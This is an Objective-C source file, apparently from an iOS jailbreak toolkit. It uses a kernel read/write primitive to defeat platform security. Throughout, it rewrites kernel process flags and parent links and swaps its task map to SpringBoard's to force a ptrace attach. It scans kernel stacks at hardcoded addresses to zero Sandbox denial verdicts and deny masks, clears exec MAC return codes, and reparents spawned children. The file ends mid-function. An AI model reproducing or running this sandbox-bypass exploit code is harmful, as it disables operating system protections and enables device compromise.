    int statOff = EPFindProcStatOffset(kernel, selfProc, getpid());
    uint8_t savedStat = 0;
    if (statOff > 0)
        (void)EPRead(kernel, selfProc + (uint64_t)statOff, &savedStat, 1);
    uint32_t lfBefore = [kernel read32OrZero:selfProc + lflagOff];
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTRACER pre lflag=0x%x statOff=0x%x stat=%u ppid=%u pptr=0x%llx",
        lfBefore, statOff, (unsigned)savedStat, (unsigned)savedPpid,
        (unsigned long long)savedPptrRaw]);
    if ((lfBefore & EP_P_LTRACED) || !savedStat || statOff <= 0) {
        if (error) *error = EPError(105, @"unexpected pre state");
        return NO;
    }
    /* Clear P_LNOATTACH/P_LTRACED/P_LSIGEXC: harmless when already clear. */
    uint32_t lfArm = (lfBefore & ~(EP_P_LNOATTACH | EP_P_LTRACED |
                                   EP_P_LSIGEXC)) | EP_P_LPPWAIT;
    if (lfArm != lfBefore)
        (void)[kernel writeBuffer:selfProc + lflagOff input:&lfArm size:4];

    uint64_t curMap = EPMapForTask(kernel, selfTask);
    BOOL swapped = (curMap == selfMap);
    if (swapped) {
        swapped = [kernel writeBuffer:selfTask + EPTaskMapOffset
                                input:&sbMap size:8];
        uint64_t mapBack = 0;
        (void)EPRead(kernel, selfTask + EPTaskMapOffset, &mapBack, 8);
        swapped = swapped && mapBack == sbMap;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTRACER swap cur=0x%llx wantSB=0x%llx ok=%d",
        (unsigned long long)curMap, (unsigned long long)sbMap, swapped]);
    if (!swapped) {
        if (error) *error = EPError(106, @"task->map swap failed");
        return NO;
    }

    EPMsgbuf mbPre = EPMsgbufSnapshot(kernel);
    uint64_t ptraceArgs[8] = {14 /* PT_ATTACHEXC */,
        (uint64_t)(uint32_t)getpid(), 0, 0, 0, 0, 0, 0};
    uint64_t ptraceRet = ~0ULL;
    NSError *ptraceErr = nil;
    BOOL ptraceOK = krw_duo_general_call_name("ptrace", ptraceArgs,
                                              &ptraceRet, &ptraceErr);
    /* Restore our map before any further syscall/logging in this process. */
    BOOL restored = [kernel writeBuffer:selfTask + EPTaskMapOffset
                                  input:&selfMap size:8];
    uint64_t mapAfter = 0;
    (void)EPRead(kernel, selfTask + EPTaskMapOffset, &mapAfter, 8);
    restored = restored && mapAfter == selfMap;
    EPLogMsgbufDelta(kernel, mbPre, @"EPTRACER_PTRACE");

    uint64_t allows = 0;
    BOOL allowsOK = EPReadProcTXMAllows(kernel, sbProc, &allows);
    uint32_t lfAfter = [kernel read32OrZero:selfProc + lflagOff];
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTRACER ptrace ok=%d ret=0x%llx err=%@ restored=%d "
        @"sbAllowsOK=%d sbAllows=0x%llx bit0=%llu selfLflag=0x%x",
        ptraceOK, (unsigned long long)ptraceRet,
        ptraceErr.localizedDescription ?: @"none", restored, allowsOK,
        (unsigned long long)allows, (unsigned long long)(allows & 1),
        lfAfter]);

    BOOL detached = NO;
    if ((lfAfter & EP_P_LTRACED) && statOff > 0) {
        uint8_t stop = 4; /* SSTOP */
        (void)[kernel writeBuffer:selfProc + (uint64_t)statOff
                            input:&stop size:1];
        uint64_t detachArgs[8] = {11 /* PT_DETACH */,
            (uint64_t)(uint32_t)getpid(), 1, 0, 0, 0, 0, 0};
        uint64_t detachRet = ~0ULL;
        NSError *detachErr = nil;
        BOOL detachOK = krw_duo_general_call_name("ptrace", detachArgs,
                                                  &detachRet, &detachErr);
        detached = detachOK && (int32_t)(uint32_t)detachRet == 0;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTRACER detach callOK=%d ret=0x%llx err=%@ ok=%d",
            detachOK, (unsigned long long)detachRet,
            detachErr.localizedDescription ?: @"none", detached]);
    }

    uint32_t lfNow = [kernel read32OrZero:selfProc + lflagOff];
    uint32_t lfClear = lfNow & ~(EP_P_LPPWAIT | EP_P_LTRACED |
                                 EP_P_LSIGEXC);
    if (lfClear != lfNow)
        (void)[kernel writeBuffer:selfProc + lflagOff input:&lfClear size:4];
    uint32_t ppidNow = [kernel read32OrZero:selfProc + 0x20];
    if (ppidNow != savedPpid) {
        (void)[kernel writeBuffer:selfProc + 0x20 input:&savedPpid size:4];
        (void)[kernel writeBuffer:selfProc + 0x10 input:&savedPptrRaw
                            size:8];
    }
    if (statOff > 0) {
        uint8_t stNow = 0;
        (void)EPRead(kernel, selfProc + (uint64_t)statOff, &stNow, 1);
        if (stNow != savedStat)
            (void)[kernel writeBuffer:selfProc + (uint64_t)statOff
                                input:&savedStat size:1];
    }
    uint32_t lfFinal = [kernel read32OrZero:selfProc + lflagOff];
    uint32_t ppidFinal = [kernel read32OrZero:selfProc + 0x20];
    uint8_t stFinal = 0;
    if (statOff > 0)
        (void)EPRead(kernel, selfProc + (uint64_t)statOff, &stFinal, 1);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTRACER cleanup detached=%d lflag=0x%x ppid=%u stat=%u",
        detached, lfFinal, ppidFinal, (unsigned)stFinal]);

    if (!allowsOK || (allows & 1) == 0) {
        if (error) *error = EPError(107, [NSString stringWithFormat:
            @"SpringBoard allowsInvalidCode not set (ptrace=0x%llx allows=0x%llx)",
            (unsigned long long)ptraceRet, (unsigned long long)allows]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"tracer=%d sbAllows=0x%llx detached=%d",
        (int)tracerPid, (unsigned long long)allows, detached];
    return YES;
}

#include <stdarg.h>

static int gEPTraceFd = -1;
static void EPTraceOpen(void) {
    if (gEPTraceFd >= 0) return;
    NSString *dir = [TCVirtualFS.shared.rootPath
        stringByAppendingPathComponent:@"Logs"];
    [NSFileManager.defaultManager createDirectoryAtPath:dir
        withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *path = [dir stringByAppendingPathComponent:@"eps_trace.txt"];
    gEPTraceFd = open(path.fileSystemRepresentation,
                      O_WRONLY | O_CREAT | O_APPEND, 0644);
    int e = errno;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSTRACE open fd=%d errno=%d path=%@", gEPTraceFd, e, path]);
}
static ssize_t EPTrace(const char *fmt, ...) {
    if (gEPTraceFd < 0) return -1;
    char buf[320];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0) return -1;
    if (n > (int)sizeof(buf)) n = (int)sizeof(buf);
    return write(gEPTraceFd, buf, (size_t)n);
}

typedef struct {
    uint64_t targetThread;
    uint64_t lockAddr;
    uint64_t msgAddr;
    uint64_t slide;
    volatile int ready;
    volatile int go;
    volatile int finished;
    volatile int patched;
    volatile unsigned attempts;
    volatile int hitWhich;
    volatile uint64_t hitLrRaw;
    volatile uint64_t hitSlot;
    volatile uint64_t hitKsp;
    volatile uint64_t hitResBefore;
    volatile uint64_t hitResAfter;
    volatile uint64_t hitArgs;
    volatile uint64_t hitDenyBefore;
    volatile uint64_t hitDenyAfter;
    volatile int hitWroteRes;
    volatile int hitWroteDeny;
} EPSelfStackCtx;

/* Runs on a thread created before the task->map swap (so its thread->map is
 * our own map). Waits for the main thread to park inside the Sandbox
 * evaluator reporting lock, finds the evaluator frame on the main thread's
 * kernel stack, zeroes its denial verdict, then releases the lock. */
static void *EPSelfStackHelper(void *arg) {
    EPSelfStackCtx *ctx = (EPSelfStackCtx *)arg;
    TCKernel *kernel = TCKernel.shared;
    uint64_t cands[4] = {
        0xfffffe000a856c48ULL + ctx->slide,
        0xfffffe000a857e90ULL + ctx->slide,
        0xfffffe000a86689cULL + ctx->slide,
        0xfffffe000a86fdf4ULL + ctx->slide
    };
    uint8_t *buf = malloc(0x4000);
    EPTrace("H start buf=%d\n", buf != NULL);
    ctx->ready = 1;
    while (!ctx->go && !ctx->finished) usleep(1000);
    EPTrace("H go finished=%d\n", ctx->finished);
    BOOL patched = NO;
    unsigned attempts = 0;
    if (buf && !ctx->finished) {
        for (int attempt = 0; attempt < 1500 && !patched && !ctx->finished;
             ++attempt) {
            attempts++;
            usleep(1000);
            if (attempt == 0) EPTrace("H loop0 pre-read\n");
            uint64_t ksRaw = 0, kspRaw = 0;
            if (!EPRead(kernel, ctx->targetThread + 0x150, &ksRaw, 8)) {
                if (attempt == 0) EPTrace("H loop0 read-fail\n");
                continue;
            }
            if (attempt == 0)
                EPTrace("H loop0 read-ok ks=0x%llx\n",
                        (unsigned long long)ksRaw);
            uint64_t kstack = EPNormalizePointer(ksRaw);
            if (!EPIsKernelPointer(kstack) ||
                !EPRead(kernel, kstack + 0x60, &kspRaw, 8)) continue;
            uint64_t ksp = EPNormalizePointer(kspRaw);
            if (!EPIsKernelPointer(ksp)) continue;
            uint64_t base = ksp & ~0x3fffULL;
            BOOL readOK = YES;
            for (size_t off = 0; off < 0x4000; off += 0x1000) {
                if (!EPRead(kernel, base + off, buf + off, 0x1000)) {
                    readOK = NO;
                    break;
                }
            }
            if (!readOK) continue;
            const uint64_t *words = (const uint64_t *)buf;
            uint64_t slot = 0, lrRaw = 0;
            int which = -1;
            for (size_t i = 0; i < 0x4000 / 8; ++i) {
                uint64_t vRaw = words[i];
                uint64_t v = EPNormalizePointer(vRaw);
                int jhit = -1;
                for (int j = 0; j < 4; ++j) {
                    if (v == EPNormalizePointer(cands[j])) {
                        jhit = j;
                        break;
                    }
                }
                if (jhit < 0) continue;
                uint64_t s = base + (uint64_t)i * 8;
                if (s <= ksp || s - ksp >= 0x3000) continue;
                slot = s;
                lrRaw = vRaw;
                which = jhit;
                break;
            }
            if (!slot) {
                if ((attempt & 0x1f) == 0)
                    EPTrace("H scan attempt=%u ksp=0x%llx nohit\n",
                            attempts, (unsigned long long)ksp);
                continue;
            }
            EPTrace("H slot attempt=%u which=%d ksp=0x%llx slot=0x%llx\n",
                    attempts, which, (unsigned long long)ksp,
                    (unsigned long long)slot);
            uint64_t lr1 = 0, lr2 = 0, kspRaw2 = 0;
            (void)EPRead(kernel, slot, &lr1, 8);
            usleep(8000);
            (void)EPRead(kernel, kstack + 0x60, &kspRaw2, 8);
            (void)EPRead(kernel, slot, &lr2, 8);
            if (lr1 != lr2 || EPNormalizePointer(kspRaw2) != ksp) continue;
            uint64_t resultAddr = slot + 0x20;
            uint64_t savedX19 = 0;
            (void)EPRead(kernel, slot - 0x10, &savedX19, 8);
            uint64_t argsPtr = EPNormalizePointer(savedX19);
            uint64_t denyAddr = 0, denyBefore = 0, denyAfter = ~0ULL;
            if (EPIsKernelPointer(argsPtr) &&
                (argsPtr & 0x3fffULL) + 0xa8 <= 0x4000) {
                denyAddr = argsPtr + 0xa0;
                (void)EPRead(kernel, denyAddr, &denyBefore, 4);
            }
            uint64_t resBefore = 0, resAfter = ~0ULL;
            (void)EPRead(kernel, resultAddr, &resBefore, 8);
            uint64_t zero = 0;
            BOOL wroteRes = [kernel writeBuffer:resultAddr input:&zero size:8];
            (void)EPRead(kernel, resultAddr, &resAfter, 8);
            BOOL wroteDeny = NO;
            if (denyAddr && (uint32_t)denyBefore != 0) {
                uint32_t z32 = 0;
                wroteDeny = [kernel writeBuffer:denyAddr input:&z32 size:4];
                (void)EPRead(kernel, denyAddr, &denyAfter, 4);
            } else {
                denyAfter = denyBefore;
            }
            patched = YES;
            ctx->patched = 1;
            EPTrace("H HIT idx=%d res=0x%llx->0x%llx args=0x%llx "
                    "deny=0x%llx->0x%llx wr=%d/%d\n",
                    which, (unsigned long long)resBefore,
                    (unsigned long long)resAfter,
                    (unsigned long long)argsPtr,
                    (unsigned long long)denyBefore,
                    (unsigned long long)denyAfter, wroteRes, wroteDeny);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPSTRACE helper HIT idx=%d res=0x%llx->0x%llx "
                @"args=0x%llx deny=0x%llx->0x%llx wr=%d/%d",
                which, (unsigned long long)resBefore,
                (unsigned long long)resAfter,
                (unsigned long long)argsPtr,
                (unsigned long long)denyBefore,
                (unsigned long long)denyAfter, wroteRes, wroteDeny]);
            ctx->hitWhich = which;
            ctx->hitLrRaw = lrRaw;
            ctx->hitSlot = slot;
            ctx->hitKsp = ksp;
            ctx->hitResBefore = resBefore;
            ctx->hitResAfter = resAfter;
            ctx->hitArgs = argsPtr;
            ctx->hitDenyBefore = denyBefore;
            ctx->hitDenyAfter = denyAfter;
            ctx->hitWroteRes = wroteRes ? 1 : 0;
            ctx->hitWroteDeny = wroteDeny ? 1 : 0;
        }
    }
    if (buf) free(buf);
    ctx->attempts = attempts;
    EPTrace("H unlock-pre patched=%d attempts=%u\n", patched,
            attempts);
    /* Release the reporting lock so our parked syscall can continue. */
    {
        uint64_t zero = 0;
        BOOL zmsg = [kernel writeBuffer:ctx->msgAddr input:&zero size:8];
        uint32_t lw = [kernel read32OrZero:ctx->lockAddr + 8];
        uint32_t cleared = lw & ~0x10000u;
        BOOL wl = [kernel writeBuffer:ctx->lockAddr + 8 input:&cleared
                                  size:4];
        uint32_t back = [kernel read32OrZero:ctx->lockAddr + 8];
        EPTrace("H unlock-done zmsg=%d wl=%d lw=0x%x cleared=0x%x "
                "back=0x%x\n", zmsg, wl, lw, cleared, back);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPSTRACE helper unlock-done zmsg=%d wl=%d lw=0x%x "
            @"cleared=0x%x back=0x%x", zmsg, wl, lw, cleared, back]);
    }
    return NULL;
}

#include <time.h>

typedef struct {
    uint64_t targetThread;
    uint64_t lockAddr;
    uint64_t msgAddr;
    uint64_t slide;
    uint64_t sbMap;
    uint64_t kernLo;
    uint64_t kernHi;
    uint64_t postLo;
    uint64_t postHi;
    uint64_t loadMachLr;
    uint64_t allprocAddr;
    uint64_t selfProc;
    uint32_t selfPid;
    uint64_t kstackPtr;
    volatile int ready;
    volatile int go;
    volatile int finished;
    volatile int verdictHit;
    volatile int hitDistinct;
    volatile int hitWroteRes;
    volatile int hitWroteDeny;
    volatile int ppidPatched;
    volatile int mapPatched;
    volatile int mapWrites;
    volatile int macReturnPatched;
    volatile int macReturnNonzero;
    volatile int scanCount;
    volatile int scanReadFails;
    volatile int fastPolls;
    volatile int kernLrCount;
    volatile uint64_t kernLrs[16];
    volatile uint64_t hitSlots[8];
    volatile uint64_t hitSlot;
    volatile uint64_t hitLr;
    volatile uint64_t hitRes;
    volatile uint64_t hitResAfter;
    volatile uint64_t hitArgs;
    volatile uint32_t hitDenyBefore;
    volatile uint32_t hitDenyAfter;
    volatile uint64_t childProc;
    volatile uint32_t childPid;
    volatile uint32_t childPpidBefore;
    volatile uint64_t firstHeadProc;
    volatile uint32_t firstHeadProcPid;
    volatile uint32_t firstHeadProcPpid;
    volatile uint64_t kernLrSlot;
    volatile uint64_t kernSp;
    volatile uint64_t loadSlot;
    volatile uint64_t imgp;
    volatile uint64_t lastKernLr;
    volatile uint64_t mapSlot;
    volatile uint64_t mapLrSlot;
    volatile uint64_t mapLr;
    volatile uint64_t mapBefore;
    volatile uint64_t mapAfter;
    volatile uint64_t waitSlotHigh;
    volatile uint64_t unwindMaxWaitMs;
    volatile int rearmCount;
} EPSpawnPatchCtx;

static uint64_t EPSpawnNowMs(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000ULL + (uint64_t)ts.tv_nsec / 1000000ULL;
}

static BOOL EPSpawnClearLock(TCKernel *kernel, EPSpawnPatchCtx *ctx) {
    uint64_t zero = 0;
    (void)[kernel writeBuffer:ctx->msgAddr input:&zero size:8];
    uint32_t lw = [kernel read32OrZero:ctx->lockAddr + 8];
    uint32_t cleared = lw & ~0x10000u;
    BOOL w = YES;
    if (cleared != lw)
        w = [kernel writeBuffer:ctx->lockAddr + 8 input:&cleared size:4];
    return w;
}

static uint64_t EPSpawnGetKSP(TCKernel *kernel, EPSpawnPatchCtx *ctx) {
    uint64_t ksRaw = 0, kspRaw = 0;
    if (!EPRead(kernel, ctx->targetThread + 0x150, &ksRaw, 8)) return 0;
    uint64_t kstack = EPNormalizePointer(ksRaw);
    if (!EPIsKernelPointer(kstack)) return 0;
    if (!EPRead(kernel, kstack + 0x60, &kspRaw, 8)) return 0;
    uint64_t ksp = EPNormalizePointer(kspRaw);
    return EPIsKernelPointer(ksp) ? ksp : 0;
}

/* Only sb_evaluate()'s reporting call site has the verdict-qword geometry:
 * report saves x30 at sp_report+0x118 (slot), so sp_eval = slot+8,
 * result qword [sp_eval+0x18] = slot+0x20, and eval's saved x19 (the
 * sandbox args/profile pointer whose +0xa0 is the deny mask) = slot+0x60. */
static BOOL EPSpawnIsSandboxVerdictLr(uint64_t v, uint64_t slide) {
    return v == (0xfffffe000a86fdf4ULL + slide);
}

static void EPSpawnNoteKernLr(EPSpawnPatchCtx *ctx, uint64_t v) {
    int n = ctx->kernLrCount;
    if (n >= 16) return;
    for (int i = 0; i < n; ++i)
        if (ctx->kernLrs[i] == v) return;
    ctx->kernLrs[n] = v;
    ctx->kernLrCount = n + 1;
}

static void EPSpawnTryPatchMap(TCKernel *kernel, EPSpawnPatchCtx *ctx,
                               uint64_t lr) {
    if (!ctx->kernSp || !ctx->kernLrSlot) return;
    uint64_t ksp = EPSpawnGetKSP(kernel, ctx);
    if (!ksp || ksp > ctx->kernSp) return;
    uint64_t mapSlot = ctx->kernSp + 0x40;
    uint64_t before = 0;
    if (!EPRead(kernel, mapSlot, &before, 8)) return;
    uint64_t beforeNorm = EPNormalizePointer(before);
    if (!EPIsKernelPointer(beforeNorm) || beforeNorm == ctx->sbMap) return;
    BOOL w = [kernel writeBuffer:mapSlot input:&ctx->sbMap size:8];
    uint64_t after = 0;
    (void)EPRead(kernel, mapSlot, &after, 8);
    if (w && after == ctx->sbMap) {
        ctx->mapPatched++;
        ctx->mapWrites++;
        ctx->mapSlot = mapSlot;
        ctx->mapLrSlot = ctx->kernLrSlot;
        ctx->mapLr = lr;
        ctx->mapBefore = before;
        ctx->mapAfter = after;
    }
}

static void EPSpawnTryResolveImgp(TCKernel *kernel, EPSpawnPatchCtx *ctx,
                                  uint64_t slot) {
    if (!slot) return;
    uint64_t K = slot + 8;
    uint64_t imgpRaw = 0;
    if (!EPRead(kernel, K + 0x1c8, &imgpRaw, 8)) return;
    uint64_t imgp = EPNormalizePointer(imgpRaw);
    if (!EPIsKernelPointer(imgp)) return;
    uint64_t vfsRaw = 0, thRaw = 0;
    if (!EPRead(kernel, imgp + 0x2a8, &vfsRaw, 8)) return;
    if (!EPRead(kernel, imgp + 0x2b8, &thRaw, 8)) return;
    uint64_t vfs = EPNormalizePointer(vfsRaw);
    uint64_t th = EPNormalizePointer(thRaw);
    if (!EPIsKernelPointer(vfs) || !EPIsKernelPointer(th)) return;
    ctx->kernLrSlot = slot;
    ctx->kernSp = K;
    ctx->imgp = imgp;
}

static int EPSpawnScanStack(TCKernel *kernel, EPSpawnPatchCtx *ctx,
                            uint8_t *buf) {
    uint64_t ksRaw = 0;
    if (!EPRead(kernel, ctx->targetThread + 0x150, &ksRaw, 8)) {
        ctx->scanReadFails++;
        return 0;
    }
    uint64_t kstack = EPNormalizePointer(ksRaw);
    if (!EPIsKernelPointer(kstack)) {
        ctx->scanReadFails++;
        return 0;
    }
    ctx->kstackPtr = kstack;
    uint64_t base = kstack & ~0x3fffULL;
    uint64_t kspRaw = 0, ksp = 0;
    if (EPRead(kernel, kstack + 0x60, &kspRaw, 8))
        ksp = EPNormalizePointer(kspRaw);
    uint64_t start = base;
    if (EPIsKernelPointer(ksp) && ksp >= base && ksp < base + 0x4000)
        start = ksp & ~7ULL;
    size_t len = (size_t)(base + 0x4000 - start);
    if (len > 0x4000 || len < 0x40) { start = base; len = 0x4000; }
    for (size_t off = 0; off < len; off += 0x1000) {
        size_t chunk = len - off > 0x1000 ? 0x1000 : len - off;
        if (!EPRead(kernel, start + off, buf + off, chunk)) {
            ctx->scanReadFails++;
            return 0;
        }
    }
    ctx->scanCount++;
    int actions = 0;
    const uint64_t *words = (const uint64_t *)buf;
    size_t nwords = len / 8;
    int patchedAny = 0;
    uint64_t highSlot = 0;
    uint64_t bestLoadSlot = 0;
    for (size_t i = 0; i < nwords; ++i) {
        uint64_t vRaw = words[i];
        uint64_t v = EPNormalizePointer(vRaw);
        if (!EPIsKernelPointer(v)) continue;
        uint64_t slot = start + (uint64_t)i * 8;
        if (EPSpawnIsSandboxVerdictLr(v, ctx->slide) &&
            slot + 0x68 <= base + 0x4000) {
            uint64_t res = 0;
            if (EPRead(kernel, slot + 0x20, &res, 8) &&
                ((res >> 32) == 0x60000005ULL)) {
                uint64_t sxRaw = 0, args = 0;
                (void)EPRead(kernel, slot + 0x60, &sxRaw, 8);
                args = EPNormalizePointer(sxRaw);
                uint64_t zero = 0;
                BOOL wroteRes = [kernel writeBuffer:slot + 0x20
                                               input:&zero size:8];
                uint64_t resAfter = 0;
                (void)EPRead(kernel, slot + 0x20, &resAfter, 8);
                BOOL wroteDeny = NO;
                uint32_t denyBefore = 0, denyAfter = 0;
                if (EPIsKernelPointer(args)) {
                    (void)EPRead(kernel, args + 0xa0, &denyBefore, 4);
                    if (denyBefore != 0) {
                        uint32_t z32 = 0;
                        wroteDeny = [kernel writeBuffer:args + 0xa0
                                                  input:&z32 size:4];
                        (void)EPRead(kernel, args + 0xa0, &denyAfter, 4);
                    }
                }
                ctx->verdictHit++;
                BOOL known = NO;
                for (int hi = 0; hi < ctx->hitDistinct && hi < 8; ++hi) {
                    if (ctx->hitSlots[hi] == slot) { known = YES; break; }
                }
                if (!known && ctx->hitDistinct < 8)
                    ctx->hitSlots[ctx->hitDistinct++] = slot;
                ctx->hitSlot = slot;
                ctx->hitLr = v;
                ctx->hitRes = res;
                ctx->hitResAfter = resAfter;
                ctx->hitArgs = args;
                ctx->hitDenyBefore = denyBefore;
                ctx->hitDenyAfter = denyAfter;
                ctx->hitWroteRes = wroteRes ? 1 : 0;
                ctx->hitWroteDeny = wroteDeny ? 1 : 0;
                patchedAny = 1;
                highSlot = slot;
                actions++;
            }
        }
        if (v >= ctx->kernLo && v < ctx->kernHi)
            EPSpawnNoteKernLr(ctx, v);
        if (v == ctx->loadMachLr && slot > bestLoadSlot)
            bestLoadSlot = slot;
    }
    if (patchedAny) {
        ctx->waitSlotHigh = highSlot;
        (void)EPSpawnClearLock(kernel, ctx);
    }
    if (!ctx->kernLrSlot && bestLoadSlot) {
        ctx->loadSlot = bestLoadSlot;
        EPSpawnTryResolveImgp(kernel, ctx, bestLoadSlot);
    }
    if (ctx->kernLrSlot) {
        uint64_t svRaw = 0;
        if (EPRead(kernel, ctx->kernLrSlot, &svRaw, 8)) {
            uint64_t sv = EPNormalizePointer(svRaw);
            ctx->lastKernLr = sv;
            if (!ctx->mapPatched && ctx->postLo && ctx->postHi &&
                sv >= ctx->postLo && sv < ctx->postHi)
                EPSpawnTryPatchMap(kernel, ctx, sv);
        }
    }
    return actions;
}

static int EPSpawnScrubStale(TCKernel *kernel, EPSpawnPatchCtx *ctx) {
    uint64_t ksRaw = 0;
    if (!EPRead(kernel, ctx->targetThread + 0x150, &ksRaw, 8)) return 0;
    uint64_t kstack = EPNormalizePointer(ksRaw);
    if (!EPIsKernelPointer(kstack)) return 0;
    uint64_t base = kstack & ~0x3fffULL;
    uint8_t *buf = malloc(0x4000);
    if (!buf) return 0;
    for (size_t off = 0; off < 0x4000; off += 0x1000) {
        if (!EPRead(kernel, base + off, buf + off, 0x1000)) {
            free(buf);
            return 0;
        }
    }
    int scrubbed = 0;
    const uint64_t *words = (const uint64_t *)buf;
    for (size_t i = 0; i + 0x68 / 8 < 0x4000 / 8; ++i) {
        uint64_t v = EPNormalizePointer(words[i]);
        if (!EPSpawnIsSandboxVerdictLr(v, ctx->slide)) continue;
        uint64_t slot = base + (uint64_t)i * 8;
        uint64_t res = 0;
        if (!EPRead(kernel, slot + 0x20, &res, 8)) continue;
        if ((res >> 32) != 0x60000005ULL) continue;
        uint64_t zero = 0;
        if ([kernel writeBuffer:slot + 0x20 input:&zero size:8])
            scrubbed++;
    }
    free(buf);
    return scrubbed;
}

static void *EPSpawnPatchHelper(void *arg) {
    EPSpawnPatchCtx *ctx = (EPSpawnPatchCtx *)arg;
    TCKernel *kernel = TCKernel.shared;
    uint8_t *buf = malloc(0x4000);
    ctx->ready = 1;
    while (!ctx->go && !ctx->finished) usleep(100);
    uint64_t t0 = EPSpawnNowMs();
    uint64_t prevHead = 0;
    int seenVerdict = 0;
    int fastLeft = 0;
    BOOL waitingUnwind = NO;
    uint64_t waitStartMs = 0;
    while (!ctx->finished && buf) {
        uint64_t elapsed = EPSpawnNowMs() - t0;
        if (elapsed > 8000) break;
        if (!ctx->ppidPatched && ctx->allprocAddr && !waitingUnwind) {
            uint64_t headRaw = 0;
            if (EPRead(kernel, ctx->allprocAddr, &headRaw, 8)) {
                uint64_t p = EPNormalizePointer(headRaw);
                if (p && p != prevHead) {
                    uint64_t probe = p;
                    for (int hop = 0; hop < 6 && EPIsKernelPointer(probe);
                         ++hop) {
                        uint32_t pid = 0, ppid = 0;
                        BOOL r1 = EPRead(kernel, probe + 0x60, &pid, 4);
                        BOOL r2 = EPRead(kernel, probe + 0x20, &ppid, 4);
                        if (r1 && r2) {
                            if (ctx->firstHeadProc == 0) {
                                ctx->firstHeadProc = probe;
                                ctx->firstHeadProcPid = pid;
                                ctx->firstHeadProcPpid = ppid;
                            }
                            if (pid > 1 && pid != ctx->selfPid &&
                                ppid == ctx->selfPid) {
                                uint32_t one = 1;
                                BOOL w = [kernel writeBuffer:probe + 0x20
                                                       input:&one size:4];
                                uint32_t back = 0;
                                (void)EPRead(kernel, probe + 0x20, &back, 4);
                                if (w && back == 1) {
                                    ctx->ppidPatched = 1;
                                    ctx->childProc = probe;
                                    ctx->childPid = pid;
                                    ctx->childPpidBefore = ppid;
                                }
                                break;
                            }
                        }
                        uint64_t nextRaw = 0;
                        if (!EPRead(kernel, probe, &nextRaw, 8)) break;
                        uint64_t next = EPNormalizePointer(nextRaw);
                        if (!next || next == probe) break;
                        probe = next;
                    }
                    prevHead = p;
                }
            }
        }
        if (ctx->kernLrSlot && fastLeft > 0) {
            fastLeft--;
            uint64_t svRaw = 0;
            if (EPRead(kernel, ctx->kernLrSlot, &svRaw, 8)) {
                uint64_t sv = EPNormalizePointer(svRaw);
                ctx->lastKernLr = sv;
                if (!ctx->mapPatched && ctx->postLo && ctx->postHi &&
                    sv >= ctx->postLo && sv < ctx->postHi)
                    EPSpawnTryPatchMap(kernel, ctx, sv);
            }
            if (ctx->imgp) {
                uint32_t mr = 0;
                if (EPRead(kernel, ctx->imgp + 0x2dc, &mr, 4) && mr != 0) {
                    ctx->macReturnNonzero++;
                    uint32_t z32 = 0;
                    if ([kernel writeBuffer:ctx->imgp + 0x2dc
                                       input:&z32 size:4])
                        ctx->macReturnPatched++;
                }
            }
            ctx->fastPolls++;
            if (fastLeft > 0) {
                if (ctx->finished) break;
                continue;
            }
            if (ctx->finished) break;
        }
        if (waitingUnwind) {
            uint64_t ksp = EPSpawnGetKSP(kernel, ctx);
            uint64_t waited = EPSpawnNowMs() - waitStartMs;
            if ((ksp && ksp > ctx->waitSlotHigh + 0x10) || waited > 200) {
                uint32_t lw = [kernel read32OrZero:ctx->lockAddr + 8];
                uint32_t nw = lw | 0x10000u;
                uint64_t z = 0;
                (void)[kernel writeBuffer:ctx->msgAddr input:&z size:8];
                (void)[kernel writeBuffer:ctx->lockAddr + 8
                                      input:&nw size:4];
                ctx->rearmCount++;
                if (waited > ctx->unwindMaxWaitMs)
                    ctx->unwindMaxWaitMs = waited;
                waitingUnwind = NO;
            }
            if (waitingUnwind) {
                if (ctx->finished) break;
                continue;
            }
        }
        (void)EPSpawnScanStack(kernel, ctx, buf);
        if (ctx->verdictHit != seenVerdict) {
            seenVerdict = ctx->verdictHit;
            waitStartMs = EPSpawnNowMs();
            waitingUnwind = YES;
            fastLeft = 0;
            continue;
        }
        if (ctx->kernLrSlot)
            fastLeft = ctx->mapPatched ? 32 : 64;
        usleep(ctx->kernLrSlot ? 5 : 10);
    }
    EPSpawnClearLock(kernel, ctx);
    if (buf) free(buf);
    return NULL;
}

static BOOL EPSpawnArmLock(TCKernel *kernel, uint64_t lockAddr,
                           uint64_t *lwOut, uint64_t *msgOut) {
    uint32_t lw = [kernel read32OrZero:lockAddr + 8];
    uint32_t nw = lw | 0x00410000u;
    uint64_t msgAddr = lockAddr + 0x20;
    uint64_t zero = 0;
    (void)[kernel writeBuffer:msgAddr input:&zero size:8];
    BOOL wrote = [kernel writeBuffer:lockAddr + 8 input:&nw size:4];
    uint32_t back = [kernel read32OrZero:lockAddr + 8];
    if (lwOut) *lwOut = lw;
    if (msgOut) *msgOut = msgAddr;
    return wrote && back == nw;
}

BOOL TCExecSpawnChildAttachProbe(NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(250, @"KRW is not ready");
        return NO;
    }
    TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
    TCProcessInfo *sb = [TCProcess.shared processNamed:@"SpringBoard"];
    if (!selfInfo.procAddress || !sb.procAddress) {
        if (error) *error = EPError(251, @"proc lookup failed");
        return NO;
    }
    uint64_t selfProc = selfInfo.procAddress;
    uint64_t selfTask = EPTaskForProc(kernel, selfProc, NULL);
    uint64_t sbTask = EPTaskForProc(kernel, sb.procAddress, NULL);
    uint64_t sbMap = sbTask ? EPMapForTask(kernel, sbTask) : 0;
    if (!selfTask || !sbMap) {
        if (error) *error = EPError(252, @"task/map resolution failed");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *duoOff =
        KRWDuoRemoteCallOffsetsForCurrentTarget();
    if (!duoOff) {
        if (error) *error = EPError(253, @"duo offsets unavailable");
